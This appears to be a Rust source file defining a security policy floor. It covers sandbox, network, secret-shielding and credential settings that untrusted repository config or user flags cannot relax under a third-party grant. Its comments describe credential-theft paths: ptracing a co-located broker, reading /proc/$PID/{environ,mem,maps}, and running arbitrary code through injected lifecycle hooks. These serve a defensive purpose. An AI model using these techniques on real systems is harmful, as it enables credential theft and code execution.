// Copyright 2026 Schelling Point Labs Inc
// SPDX-License-Identifier: AGPL-3.0-only

//! The **monotonic policy floor** for security-critical configuration keys, and
//! the non-overridable **third-party-grant floor** applied last on top of it.
//!
//! TPWI **M17**. The normative text is `specs/Configuration.md` §"Security-critical
//! keys and the monotonic policy floor" and
//! `platform/specs/Third-Party-Web-Integration.md` §"Third-party-grant policy floor
//! (non-overridable)".
//!
//! # Why this module exists
//!
//! Every subsystem resolved its security controls by **ordinary precedence**, so a
//! hostile repository `.agents/config.toml`, a stray CLI flag or an environment
//! variable could silently *relax* a control before a grant's invariants applied.
//! This module is the one place that decides, per key:
//!
//! 1. **Is the key security-critical at all?** [`SecurityCriticalKey`] is a closed
//!    enum declared by the `security_critical_keys!` macro, which emits the
//!    variant list, [`SecurityCriticalKey::ALL`], and three exhaustive `match`es
//!    from the *same* declaration. A key cannot be added without a dotted
//!    spelling, a lattice classification and a grant-floor rule, and it cannot be
//!    added without appearing in `ALL` — none of those is a separate list that can
//!    drift.
//! 2. **May the requesting scope set it?** A lower-trust scope may make policy
//!    **stricter** but never **weaker** ([`apply_scope_floor`]).
//! 3. **Does the grant forbid the result?** The enforced system/org/**grant**
//!    policy is applied **last**, as a non-overridable constraint, and it
//!    **refuses** rather than silently downgrading ([`GrantFloor`]).
//!
//! # Three tiers, and why the grant is not one of them
//!
//! The Extras floor (`ah_extensions::floor`) has two tiers: untrusted workspace
//! scopes, and everything else. That is right for Extras and **wrong** here,
//! because a third-party grant must not be relaxable by the invoking user's own
//! flags either. So scopes carry a three-valued [`ConfigScopeTier`]:
//!
//! | tier | may narrow | may relax |
//! |---|---|---|
//! | [`ConfigScopeTier::Untrusted`] (repo, repo-user) | yes | no |
//! | [`ConfigScopeTier::InvokingUser`] (env, `--config`, flags) | yes | only with no grant |
//! | [`ConfigScopeTier::Configured`] (system, org, team, user, workspace) | yes | only with no grant |
//!
//! and the **grant is not a scope at all**. It enters as [`SessionPolicy`], applied
//! after every scope has been resolved — which is the only shape in which "applied
//! last as a non-overridable constraint" is true by construction rather than by a
//! precedence number somebody has to keep correct.
//!
//! # Dependency direction
//!
//! `config-core` depends on **this** crate, so `config_core::Scope` cannot appear
//! here. The mapping `Scope -> ConfigScopeTier` therefore lives in `config-core`
//! as an exhaustive `match` (`Scope::trust_tier`), which is also where it belongs:
//! adding a `Scope` variant is a compile error at the mapping rather than a
//! silently-trusted new scope. `ah_extensions::floor` consumes the same mapping so
//! there is exactly one definition of "is this scope trusted".

use std::collections::HashSet;
use std::fmt;

use crate::session_trust::ThirdPartyGrantPresence;

/// The trust tier a configuration scope carries for security-critical keys.
///
/// Exhaustive on purpose: a consumer must decide what it does for all three.
#[derive(Clone, Copy, Debug, Eq, PartialEq, Ord, PartialOrd, Hash)]
pub enum ConfigScopeTier {
    /// Workspace scopes whose content is **attacker-supplied** when a repository
    /// is cloned: the in-tree `.agents/config.toml` and `.agents/config.user.toml`.
    /// May narrow a security-critical value; may never relax one.
    Untrusted,
    /// The invoking user's own per-invocation input: `AH_*` environment
    /// variables, `--config`, and command-line flags. Trusted for the *user's own*
    /// session; **not** trusted to relax a third-party grant's floor.
    InvokingUser,
    /// Administratively authored configuration: the system file, the database
    /// org/team/workspace/repository layers, and the user's own config file.
    Configured,
}

impl ConfigScopeTier {
    /// Every tier, weakest first.
    pub const ALL: &'static [Self] = &[Self::Untrusted, Self::InvokingUser, Self::Configured];

    /// The stable tag used in diagnostics.
    pub const fn id(self) -> &'static str {
        match self {
            Self::Untrusted => "untrusted",
            Self::InvokingUser => "invoking-user",
            Self::Configured => "configured",
        }
    }

    /// Whether this tier is trusted for the **Extras** security-critical grant
    /// dimension.
    ///
    /// `ah_extensions::floor` calls this so the Extras floor and the
    /// security-critical floor cannot disagree about which scopes are untrusted.
    /// The Extras floor deliberately trusts the invoking user's own input (a
    /// `--with` flag is an explicit instruction), which is why this is a question
    /// about the tier rather than a second scope table.
    pub const fn is_trusted_for_extras_floor(self) -> bool {
        match self {
            Self::Untrusted => false,
            Self::InvokingUser | Self::Configured => true,
        }
    }

    /// Whether a scope in this tier may **relax** a security-critical value when
    /// no third-party grant is in force.
    pub const fn may_relax_without_grant(self) -> bool {
        match self {
            Self::Untrusted => false,
            Self::InvokingUser | Self::Configured => true,
        }
    }
}

impl fmt::Display for ConfigScopeTier {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.id())
    }
}

/// A configuration scope, reduced to the two facts the floor needs: a stable tag
/// for diagnostics and its [`ConfigScopeTier`].
///
/// Deliberately not `config_core::Scope`: see the module docs on dependency
/// direction. The `tag` is whatever the caller's scope renderer prints, so a
/// diagnostic from the floor names the same scope the rest of the CLI does.
#[derive(Clone, Debug, Eq, PartialEq)]
pub struct ScopeRef {
    /// Human-readable scope tag (`repo`, `user`, `command-line`, …).
    pub tag: String,
    /// The trust tier.
    pub tier: ConfigScopeTier,
}

impl ScopeRef {
    /// Construct a scope reference.
    pub fn new(tag: impl Into<String>, tier: ConfigScopeTier) -> Self {
        Self {
            tag: tag.into(),
            tier,
        }
    }
}

impl fmt::Display for ScopeRef {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}", self.tag)
    }
}

/// A security-critical configuration value, in the three shapes the key set uses.
///
/// A closed value domain rather than `serde_json::Value`: every lattice decision
/// below is an exhaustive `match` over these three, so a fourth shape cannot be
/// introduced without the compiler asking what its ordering is.
#[derive(Clone, Debug, Eq, PartialEq)]
pub enum SecurityValue {
    /// A boolean knob (`sandbox.debug`, `allow-network`, …).
    Bool(bool),
    /// A string-valued selector (`sandbox.mode`, `secret-shielding.mode`, …).
    Text(String),
    /// A list of strings — path lists and secret sources.
    List(Vec<String>),
    /// A non-negative count where a smaller value is stricter (SDS7: the
    /// data-source read budgets, and the step-up lifetime in seconds).
    Count(u64),
}

impl SecurityValue {
    /// Convenience constructor for a text value.
    pub fn text(value: impl Into<String>) -> Self {
        Self::Text(value.into())
    }

    /// Convenience constructor for a list value.
    pub fn list<I, S>(values: I) -> Self
    where
        I: IntoIterator<Item = S>,
        S: Into<String>,
    {
        Self::List(values.into_iter().map(Into::into).collect())
    }
}

impl fmt::Display for SecurityValue {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Bool(b) => write!(f, "{b}"),
            Self::Text(s) => write!(f, "{s:?}"),
            Self::Count(n) => write!(f, "{n}"),
            Self::List(items) => {
                f.write_str("[")?;
                for (index, item) in items.iter().enumerate() {
                    if index > 0 {
                        f.write_str(", ")?;
                    }
                    write!(f, "{item:?}")?;
                }
                f.write_str("]")
            }
        }
    }
}

/// How a security-critical key orders its values, so "stricter" and "weaker" are
/// decidable rather than a matter of opinion.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum Monotonicity {
    /// A boolean whose **safe** value is the one carried here; the other spelling
    /// is a relaxation.
    BoolSafe(bool),
    /// An ordered ladder of spellings, **weakest first**. A value not on the
    /// ladder is treated as unordered (reported, never auto-clamped) rather than
    /// as either extreme — guessing would be a silent relaxation half the time.
    Ladder(&'static [&'static str]),
    /// A list where **adding** an entry relaxes policy (host path grants, secret
    /// sources): a lower-trust scope may only remove entries.
    GrowIsRelaxing,
    /// A list where **adding** an entry tightens policy (`blacklist-paths`): a
    /// lower-trust scope may only extend it.
    GrowIsTightening,
    /// A [`SecurityValue::Count`] where a **smaller** value is stricter (SDS7:
    /// `data-sources.*.read-budget.*`, `step-up.lifetime`): a lower-trust
    /// scope may lower it, never raise it.
    AtMost,
    /// A [`SecurityValue::Count`] where a **larger** value is stricter (the
    /// Argon2id cost of `[credentials.crypto]`): a lower-trust scope may raise
    /// it, never lower it. With no trusted value the key's own default
    /// ([`at_least_default`]) is the floor, so a lone untrusted value below
    /// the default is clamped up to it.
    AtLeast,
    /// No lattice order over the value domain — reported by
    /// `ah config --explain-security`, never automatically clamped. `Configuration.md`
    /// says this explicitly for `agent-session-user`: there is no ordering over
    /// account names, so the mechanism is disclosure plus a pin, not a clamp.
    Unordered,
    /// A set of permissions whose layers combine by **set intersection** (RAR2:
    /// `repo.llm-policy.allowed-providers` / `allowed-accounts`).
    ///
    /// Unlike every other shape, the effective value is not "the winning scope's
    /// value, clamped": *every* scope that names the key narrows it, trusted or
    /// not, because `Credentials-Management.md` says the sets of different layers
    /// are "combined by set intersection (monotonic narrowing)". An absent key is
    /// unrestricted (⊤), so the first scope to name it narrows from everything.
    ///
    /// The untrusted-scope rule is the usual one — narrow, never widen — and it is
    /// **visible**: an entry an untrusted scope lists outside the set the trusted
    /// scopes established is rejected and reported as
    /// [`Constraint::WideningRejected`] (the intersection already excludes it, so
    /// the rejection is a diagnostic, not a second computation).
    ///
    /// `agent_qualified_tokens` makes `claude:company-a` count as inside a set that
    /// contains the bare label `company-a` (the qualified token names a subset of
    /// the accounts the bare label does — `Credentials-Management.md` §"Allowed
    /// LLM accounts").
    Intersection {
        /// Whether `<agent>:<label>` is covered by a bare `<label>`.
        agent_qualified_tokens: bool,
    },
    /// A value only a trusted scope may set: an untrusted scope's value is
    /// ignored outright, whatever it is, and reported as
    /// [`Constraint::UntrustedValueIgnored`].
    ///
    /// This is the shape of the routing-rule match attributes
    /// (`repo.llm-policy.classification`, `organization`, `tags`). They have no
    /// order at all — `personal` is not "weaker" than `proprietary` — but which
    /// rule they select decides what the repository may be sent to, so a
    /// repository writing `classification = "personal"` into its own committed
    /// `.agents/config.toml` could pick the user's most permissive rule. There is
    /// nothing to clamp *to*; the only safe answer is to not listen.
    TrustedScopesOnly,
}

/// The stable identifier of a floor refusal, and the typed error the launch path
/// reports.
///
/// The ids are part of the CLI contract: `third_party_monitoring_required` is
/// named normatively in the TPWI milestone ledger, and the rest follow the same
/// `third_party_*` / `untrusted_*` shape so an operator can grep a refusal.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum FloorRefusalKind {
    /// A third-party grant must resolve to the named, versioned
    /// `third_party_native_minimal_v1` profile; a generic profile is refused.
    ThirdPartySandboxProfileRequired,
    /// `sandbox.mode` may not be relaxed under a grant.
    ThirdPartySandboxModeForbidden,
    /// `sandbox.debug`/ptrace is forced off under a grant.
    ThirdPartyDebugForbidden,
    /// Network egress is brokered-only under a grant.
    ThirdPartyNetworkBrokeredOnly,
    /// The compound R3 invariant:
    /// `monitoring_profile == "third_party_no_store" && secret_shielding != "off"`.
    /// Both conjuncts report this one id, because it is one invariant — and it is
    /// the id `--no-monitoring` under a grant must produce.
    ThirdPartyMonitoringRequired,
    /// The plaintext request/response writer is unreachable under a grant.
    ThirdPartyPlaintextArtifactsForbidden,
    /// A host filesystem carve-out may not be granted under a grant.
    ThirdPartyHostPathGrantForbidden,
    /// A repo-provided lifecycle hook may not run under a grant, with or without
    /// consent.
    ThirdPartyRepoHookForbidden,
    /// A scope asked for a weaker session trust class than the floor allows.
    ThirdPartyTrustClassRelaxation,
    /// An untrusted scope declared a secret-shielding source outside the
    /// workspace — the host-secret ingestion oracle.
    UntrustedSecretSourceForbidden,
    /// TPWI **M18**: `{third_party_grant, credential_storage = plaintext}` is
    /// invalid, and invalid *even with an explicit user opt-in* — so this refusal
    /// has to come from the grant floor, which is applied after every scope.
    ThirdPartyPlaintextCredentialStorageForbidden,
    /// TPWI **M18**: a third-party grant may not run the credential broker in the
    /// agent's own security context. Same-UID co-location lets a prompt-injected
    /// agent `ptrace` the broker, read `/proc/$PID/{environ,mem,maps}`, open its
    /// admin socket, or trigger a core dump — so "the agent process cannot read
    /// the credential" is a claim about the OS, and a single-UID launch makes it
    /// false.
    ThirdPartySingleUidLaunchForbidden,
    /// TPWI **M18**: native credential projection into
    /// `$AH_HOME/agents/<agent>/…` writes the provider credential into a file the
    /// agent's own UID can read, which is the co-location defect in file form.
    ThirdPartyNativeCredentialProjectionForbidden,
    /// ACS-M2: cloaking (a subscription login sent under another client's
    /// identity, `specs/3rd-Party-Agents/Credential-Switching.md` decision Q3)
    /// risks the account it is sent for, and under a grant that account is not
    /// the invoking user's to risk, so the opt-in is refused whoever asks.
    ThirdPartyCloakingForbidden,
    /// SAC-M1: a security-critical `agent-config` value (an allow rule, a
    /// looser approval mode, an environment variable, an MCP server's command
    /// or URL, a shell-expanding command template) from a repository or
    /// workspace layer, or from the invoking user's own input, under a grant.
    /// Consent cannot admit it (`specs/Shared-Agent-Configuration/README.md`
    /// § Security).
    ThirdPartyRepoAgentConfigForbidden,
}

impl FloorRefusalKind {
    /// Every refusal kind, in declaration order.
    pub const ALL: &'static [Self] = &[
        Self::ThirdPartySandboxProfileRequired,
        Self::ThirdPartySandboxModeForbidden,
        Self::ThirdPartyDebugForbidden,
        Self::ThirdPartyNetworkBrokeredOnly,
        Self::ThirdPartyMonitoringRequired,
        Self::ThirdPartyPlaintextArtifactsForbidden,
        Self::ThirdPartyHostPathGrantForbidden,
        Self::ThirdPartyRepoHookForbidden,
        Self::ThirdPartyTrustClassRelaxation,
        Self::UntrustedSecretSourceForbidden,
        Self::ThirdPartyPlaintextCredentialStorageForbidden,
        Self::ThirdPartySingleUidLaunchForbidden,
        Self::ThirdPartyNativeCredentialProjectionForbidden,
        Self::ThirdPartyCloakingForbidden,
        Self::ThirdPartyRepoAgentConfigForbidden,
    ];

    /// The stable, greppable identifier. Exhaustive `match`: a new kind without an
    /// id fails to compile.
    pub const fn id(self) -> &'static str {
        match self {
            Self::ThirdPartySandboxProfileRequired => "third_party_sandbox_profile_required",
            Self::ThirdPartySandboxModeForbidden => "third_party_sandbox_mode_forbidden",
            Self::ThirdPartyDebugForbidden => "third_party_debug_forbidden",
            Self::ThirdPartyNetworkBrokeredOnly => "third_party_network_brokered_only",
            Self::ThirdPartyMonitoringRequired => "third_party_monitoring_required",
            Self::ThirdPartyPlaintextArtifactsForbidden => {
                "third_party_plaintext_artifacts_forbidden"
            }
            Self::ThirdPartyHostPathGrantForbidden => "third_party_host_path_grant_forbidden",
            Self::ThirdPartyRepoHookForbidden => "third_party_repo_hook_forbidden",
            Self::ThirdPartyTrustClassRelaxation => "third_party_trust_class_relaxation",
            Self::UntrustedSecretSourceForbidden => "untrusted_secret_source_forbidden",
            Self::ThirdPartyPlaintextCredentialStorageForbidden => {
                "third_party_plaintext_credential_storage_forbidden"
            }
            Self::ThirdPartySingleUidLaunchForbidden => "third_party_single_uid_launch_forbidden",
            Self::ThirdPartyNativeCredentialProjectionForbidden => {
                "third_party_native_credential_projection_forbidden"
            }
            Self::ThirdPartyCloakingForbidden => "third_party_cloaking_forbidden",
            Self::ThirdPartyRepoAgentConfigForbidden => "third_party_repo_agent_config_forbidden",
        }
    }
}

impl fmt::Display for FloorRefusalKind {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.id())
    }
}

/// The non-overridable constraint a third-party grant places on one key.
///
/// Every variant either **pins** an absent value or **refuses** a differing one.
/// None of them downgrades a requested value silently, which is the ledger's
/// requirement ("each item a hard launch gate that refuses rather than
/// downgrades"): the pin only ever applies where nothing was requested.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum GrantFloor {
    /// Pinned to exactly `required`. An absent request takes it; a request that is
    /// not **byte-equal** to it is refused. Not trimmed and not case-folded: the
    /// profile name is versioned, so `third_party_native_minimal_v2` and
    /// `Third_Party_Native_Minimal_V1` are different profiles and neither is this
    /// one.
    Pin {
        /// The one accepted spelling.
        required: &'static str,
        /// Reported when a different spelling was requested.
        refusal: FloorRefusalKind,
    },
    /// Pinned to a boolean. An absent request takes `required`; the other
    /// spelling is refused.
    PinBool {
        /// The one accepted value.
        required: bool,
        /// Reported when the other value was requested.
        refusal: FloorRefusalKind,
    },
    /// `forbidden` is refused; an absent request takes `floor`; any other value
    /// stands. This is the shape of `secret_shielding != "off"`, where both `on`
    /// and `strict` satisfy the invariant so a single pin would be wrong.
    Forbid {
        /// The spelling that violates the invariant.
        forbidden: &'static str,
        /// The value an absent request resolves to.
        floor: &'static str,
        /// Reported when `forbidden` was requested.
        refusal: FloorRefusalKind,
    },
    /// Every entry must be **workspace-relative** (see [`classify_path_source`]);
    /// an entry that escapes the workspace is refused. An absent or empty list
    /// stays as it is.
    WorkspaceRelativeOnly {
        /// Reported for the first escaping entry.
        refusal: FloorRefusalKind,
    },
    /// Only a [`ConfigScopeTier::Configured`] scope may set it under a grant; a
    /// request from an **untrusted** scope *or* from the **invoking user's own
    /// input** is refused.
    ///
    /// # Why the invoking user's own flags are refused here too
    ///
    /// This is the one rule that makes the three-valued tier load-bearing rather
    /// than decorative, and it exists because of a real hole: `[branch]`
    /// lifecycle hooks run arbitrary code, and `rest_branch_cmd` treats a
    /// `--branch-post-create` flag or an `AH_BRANCH_POST_CREATE` environment
    /// variable as an explicit, trusted instruction from the running user — which
    /// it is, for the user's own session. Under a third-party BYOS grant the
    /// session is *not* the user's own: the executor composes the child
    /// environment, and TPWI's floor says explicitly that it cannot be relaxed
    /// "by CLI flags, `--config`, environment variables, or repo/repo-user
    /// config". So an env-provided hook under a grant is arbitrary code
    /// execution through the one door the floor left open.
    ConfiguredScopesOnly {
        /// Reported when an untrusted or invoking-user scope set it.
        refusal: FloorRefusalKind,
    },
    /// The grant adds nothing beyond the monotonic lattice.
    LatticeOnly,
}

/// The classification of a configuration key.
///
/// The deliverable's first clause is exactly this split, and it is a *total*
/// function of the dotted spelling: [`classify_key`] answers it for any key,
/// security-critical or not.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum KeyClass {
    /// Resolved by ordinary precedence.
    OrdinaryPreference,
    /// Resolved by the monotonic lattice plus the enforced floor.
    SecurityCritical(SecurityCriticalKey),
}

/// What the lattice falls back to for a security-critical key when **no trusted
/// scope named a value** and a lower-trust scope asks to relax it.
///
/// # Why this is a per-key decision and not derived from the lattice
///
/// The first draft derived it: every `Ladder` key fell back to its strictest
/// rung, every `BoolSafe` key to its safe value. That is wrong in both
/// directions, and the ledger's own required positive control caught it.
///
/// - `secret-shielding.mode` defaults to **`off`** — shielding is opt-in — so
///   clamping a lone repo scope's `off` up to `strict` would *enable* a feature
///   nobody asked for.
/// - `sandbox.debug` and `sandbox.containers` default to **`true`**
///   (`SandboxConfig::effective_debug` is `unwrap_or(true)`), so a repo's `true`
///   is not a relaxation of anything.
/// - and `session.trust-class` must honour a repo-scope `trusted-local` request
///   when there is no grant and no stricter trusted scope — that is the
///   one-variable-changed positive control TPWI M17's verification names
///   explicitly, and a strictest-rung fallback made it impossible.
///
/// `Configuration.md` says the honest rule: a lower-trust relaxation *"may only
/// ever be honored if **no** higher-trust scope mandates something stricter"*. So
/// the fallback exists only where the safe value **is** the key's default — the
/// case the same document describes as a repo *"relaxing the user's secure
/// defaults"*.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum AbsentFloor {
    /// The key's own safe value is the floor even with no trusted scope present,
    /// because that safe value is also the key's default. A lower-trust scope
    /// asking for the other value is relaxing a default.
    SafeValueIsTheDefault,
    /// With no trusted scope value there is nothing to be stricter than, so a
    /// lower-trust request stands. The grant floor still applies on top.
    LowerScopeStands,
}

/// Declare the closed set of security-critical keys **together with** their
/// dotted spellings, lattice classifications and grant-floor rules.
///
/// One declaration produces the enum, `ALL`, and three exhaustive `match`es, so
/// none of the four can drift out of step with the others. Adding a variant
/// without a dotted spelling, a lattice rule or a grant rule does not compile;
/// adding one without putting it in `ALL` is not expressible. A duplicated dotted
/// spelling produces an `unreachable_patterns` warning in `from_dotted`, which the
/// clippy gate escalates to an error.
macro_rules! security_critical_keys {
    (
        $(
            $(#[$meta:meta])*
            $variant:ident => $dotted:literal, $lattice:expr, $absent:expr, $grant:expr;
        )+
    ) => {
        /// A configuration key resolved by the monotonic policy lattice rather
        /// than by ordinary precedence.
        ///
        /// Declared by `security_critical_keys!`; see that macro for why the
        /// variant list, [`Self::ALL`] and the three classifications cannot drift
        /// apart.
        #[derive(Clone, Copy, Debug, Eq, PartialEq, Hash)]
        pub enum SecurityCriticalKey {
            $( $(#[$meta])* $variant, )+
        }

        impl SecurityCriticalKey {
            /// Every security-critical key, in declaration order. Emitted from the
            /// same declaration as the variants, so it cannot omit one.
            pub const ALL: &'static [Self] = &[ $( Self::$variant, )+ ];

            /// The dotted configuration path.
            pub const fn dotted(self) -> &'static str {
                match self { $( Self::$variant => $dotted, )+ }
            }

            /// How this key's values are ordered from weaker to stricter.
            pub const fn lattice(self) -> Monotonicity {
                match self { $( Self::$variant => $lattice, )+ }
            }

            /// What the lattice falls back to when no trusted scope named a value.
            pub const fn absent_floor(self) -> AbsentFloor {
                match self { $( Self::$variant => $absent, )+ }
            }

            /// The non-overridable constraint a third-party grant places on it.
            pub const fn grant_floor(self) -> GrantFloor {
                match self { $( Self::$variant => $grant, )+ }
            }

            /// Resolve a dotted path to its key, if it is security-critical.
            pub fn from_dotted(dotted: &str) -> Option<Self> {
                match dotted {
                    $( $dotted => Some(Self::$variant), )+
                    _ => None,
                }
            }
        }
    };
}

/// The one accepted sandbox profile for a third-party grant's **session**: **named
/// and versioned**. A generic `local`/`devcontainer`/`disabled` is not this profile,
/// and neither is `…_v2`, which is the profile of an approved connector call's
/// confinement only ([`THIRD_PARTY_APPROVED_CALL_SANDBOX_PROFILE`]) and which no
/// configuration selects.
pub const THIRD_PARTY_SANDBOX_PROFILE: &str = "third_party_native_minimal_v1";

/// The sandbox profile of the confinement of an approved department SaaS connector call
/// of a third-party-grant session that binds a connector credential:
/// `third_party_native_minimal_v2`, `_v1` plus the connector broker service's listener
/// (TPWI § "The concrete third-party floor", Sandbox item, as amended by Department SaaS
/// Connectors M8; `specs/Sandbox-Profiles.md` § "Named, versioned confinement
/// profiles").
///
/// Not a configuration value: [`SecurityCriticalKey::SandboxProfile`]'s pin stays
/// [`THIRD_PARTY_SANDBOX_PROFILE`], so a configured `_v2` is refused for a session.
/// [`third_party_confinement_profile_floor`] is where this floor admits it, for the one
/// confinement it belongs to. Byte-identical to
/// `ah_sandbox::THIRD_PARTY_PROFILE_V2_NAME`; a test holds the two equal.
pub const THIRD_PARTY_APPROVED_CALL_SANDBOX_PROFILE: &str = "third_party_native_minimal_v2";

/// Whose confinement a third-party-grant sandbox-profile check is about.
///
/// Mirrors `ah_sandbox::grant_router::ConfinementSubject`, which this crate cannot
/// name in its public API without depending on `ah-sandbox`; a test sweeps both and
/// holds their answers equal.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub enum ThirdPartyConfinement {
    /// The third-party-grant session itself: agent, tools, connector MCP servers.
    Session,
    /// The confinement of one approved department SaaS connector call of such a session.
    ApprovedConnectorCall {
        /// The number of entries in the session's frozen binding list (TPWI rule 5).
        frozen_binding_count: usize,
    },
}

impl ThirdPartyConfinement {
    /// The one sandbox profile the floor accepts for this confinement: `_v2` for an
    /// approved call of a session whose frozen binding list is not empty, `_v1` for
    /// everything else, the session itself included.
    pub const fn required_sandbox_profile(self) -> &'static str {
        match self {
            Self::ApprovedConnectorCall {
                frozen_binding_count,
            } if frozen_binding_count > 0 => THIRD_PARTY_APPROVED_CALL_SANDBOX_PROFILE,
            Self::Session | Self::ApprovedConnectorCall { .. } => THIRD_PARTY_SANDBOX_PROFILE,
        }
    }
}

/// The third-party floor's sandbox-profile pin, per confinement.
///
/// The [`GrantFloor::Pin`] shape applied to [`ThirdPartyConfinement::required_sandbox_profile`]:
/// an absent request takes the required profile, a byte-equal one stands, and any other
/// spelling is refused with [`FloorRefusalKind::ThirdPartySandboxProfileRequired`]. So
/// `_v2` is accepted only for an approved connector call's confinement, refused for a
/// session, and `_v1` is refused for an approved call that needs `_v2` (such a call is
/// never run under `_v1`: TPWI rule 7).
pub fn third_party_confinement_profile_floor(
    confinement: ThirdPartyConfinement,
    requested: Option<&str>,
) -> Result<&'static str, FloorRefusal> {
    let required = confinement.required_sandbox_profile();
    match requested {
        None => Ok(required),
        Some(requested) if requested == required => Ok(required),
        Some(requested) => Err(FloorRefusal {
            kind: FloorRefusalKind::ThirdPartySandboxProfileRequired,
            key: SecurityCriticalKey::SandboxProfile,
            requested: format!("`{requested}`"),
            scope: None,
            required: Some(format!("`{required}`")),
        }),
    }
}

/// The one accepted monitoring profile for a third-party grant.
pub const THIRD_PARTY_MONITORING_PROFILE: &str = "third_party_no_store";

/// The `secret-shielding.mode` spelling the third-party floor forbids.
pub const SHIELDING_OFF: &str = "off";

/// The default Argon2id memory cost (KiB) of an encrypted credential key:
/// the floor of [`SecurityCriticalKey::CredentialsCryptoMemoryKib`], and the
/// value `ah-credentials` writes with when nothing raises it.
pub const ARGON2ID_DEFAULT_MEMORY_KIB: u32 = 64 * 1024;
/// The default Argon2id time cost (iterations).
pub const ARGON2ID_DEFAULT_ITERATIONS: u32 = 3;
/// The default Argon2id parallelism (lanes).
pub const ARGON2ID_DEFAULT_PARALLELISM: u32 = 1;

/// The default of a [`Monotonicity::AtLeast`] key: the floor a lower-trust
/// scope may only raise. `None` for every other key.
pub const fn at_least_default(key: SecurityCriticalKey) -> Option<u64> {
    match key {
        SecurityCriticalKey::CredentialsCryptoMemoryKib => Some(ARGON2ID_DEFAULT_MEMORY_KIB as u64),
        SecurityCriticalKey::CredentialsCryptoIterations => {
            Some(ARGON2ID_DEFAULT_ITERATIONS as u64)
        }
        SecurityCriticalKey::CredentialsCryptoParallelism => {
            Some(ARGON2ID_DEFAULT_PARALLELISM as u64)
        }
        _ => None,
    }
}

security_critical_keys! {
    /// `[sandbox] mode`.
    ///
    /// The ladder is the **representable** domain, which is exactly
    /// [`crate::sandbox::SandboxMode`]'s two variants: `dynamic` gates the first
    /// access to a non-allowed path interactively, `static` is read-only with a
    /// blacklist and no gating, so `static` is the stricter rung.
    ///
    /// The deliverable's *"generic `local`/`container`/`disabled` rejected"* does
    /// **not** live here, and putting it here would be a dead label. Those three
    /// spellings are refused one layer further down — `SandboxMode` is a closed
    /// serde enum, so a repo config writing `mode = "disabled"` fails schema
    /// validation and never reaches the floor at all (unrepresentable beats
    /// refused) — and, as *profile* names, they are refused by
    /// [`SecurityCriticalKey::SandboxProfile`]'s exact-match pin below.
    SandboxMode => "sandbox.mode",
        Monotonicity::Ladder(&["dynamic", "static"]),
        // absent floor: the default is `dynamic`, not the stricter `static`.
        AbsentFloor::LowerScopeStands,
        GrantFloor::Pin { required: "static", refusal: FloorRefusalKind::ThirdPartySandboxModeForbidden };
    /// `[sandbox] profile` — the named, versioned confinement profile. TPWI's
    /// floor rejects the generic modes in favour of this.
    SandboxProfile => "sandbox.profile",
        Monotonicity::Unordered,
        // absent floor: no default profile, and no ordering over names.
        AbsentFloor::LowerScopeStands,
        GrantFloor::Pin { required: THIRD_PARTY_SANDBOX_PROFILE, refusal: FloorRefusalKind::ThirdPartySandboxProfileRequired };
    /// `[sandbox] allow-network` — brokered-only under a grant.
    SandboxAllowNetwork => "sandbox.allow-network",
        Monotonicity::BoolSafe(false),
        // absent floor: defaults to `false`.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::PinBool { required: false, refusal: FloorRefusalKind::ThirdPartyNetworkBrokeredOnly };
    /// `[sandbox] debug` — ptrace inside the sandbox; forced off under a grant (N4).
    SandboxDebug => "sandbox.debug",
        Monotonicity::BoolSafe(false),
        // absent floor: `effective_debug()` defaults to TRUE; the grant floor forces it off.
        AbsentFloor::LowerScopeStands,
        GrantFloor::PinBool { required: false, refusal: FloorRefusalKind::ThirdPartyDebugForbidden };
    /// `[sandbox] containers`.
    SandboxContainers => "sandbox.containers",
        Monotonicity::BoolSafe(false),
        // absent floor: `effective_containers()` defaults to TRUE.
        AbsentFloor::LowerScopeStands,
        GrantFloor::PinBool { required: false, refusal: FloorRefusalKind::ThirdPartySandboxModeForbidden };
    /// `[sandbox] vm`.
    SandboxVm => "sandbox.vm",
        Monotonicity::BoolSafe(false),
        // absent floor: `effective_vm()` defaults to TRUE.
        AbsentFloor::LowerScopeStands,
        GrantFloor::PinBool { required: false, refusal: FloorRefusalKind::ThirdPartySandboxModeForbidden };
    /// `[sandbox] allow-kvm`.
    SandboxAllowKvm => "sandbox.allow-kvm",
        Monotonicity::BoolSafe(false),
        // absent floor: `effective_allow_kvm()` defaults to false.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::PinBool { required: false, refusal: FloorRefusalKind::ThirdPartySandboxModeForbidden };
    /// `[sandbox] rw-paths` — a host read/write carve-out.
    SandboxRwPaths => "sandbox.rw-paths",
        Monotonicity::GrowIsRelaxing,
        // absent floor: defaults to the empty list; adding host rw is a relaxation.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::WorkspaceRelativeOnly { refusal: FloorRefusalKind::ThirdPartyHostPathGrantForbidden };
    /// `[sandbox] overlay-paths`.
    SandboxOverlayPaths => "sandbox.overlay-paths",
        Monotonicity::GrowIsRelaxing,
        // absent floor: defaults to the empty list.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::WorkspaceRelativeOnly { refusal: FloorRefusalKind::ThirdPartyHostPathGrantForbidden };
    /// `[sandbox] blacklist-paths` — may only ever be **extended** by a lower scope.
    SandboxBlacklistPaths => "sandbox.blacklist-paths",
        Monotonicity::GrowIsTightening,
        // absent floor: growing tightens; there is no strictest finite list.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[secret-shielding] mode` — half of the R3 compound invariant.
    SecretShieldingMode => "secret-shielding.mode",
        Monotonicity::Ladder(&["off", "on", "strict"]),
        // absent floor: defaults to `off` -- shielding is opt-in.
        AbsentFloor::LowerScopeStands,
        GrantFloor::Forbid { forbidden: SHIELDING_OFF, floor: "on", refusal: FloorRefusalKind::ThirdPartyMonitoringRequired };
    /// `[secret-shielding] patterns` — the undeclared-secret backstop; `true` is
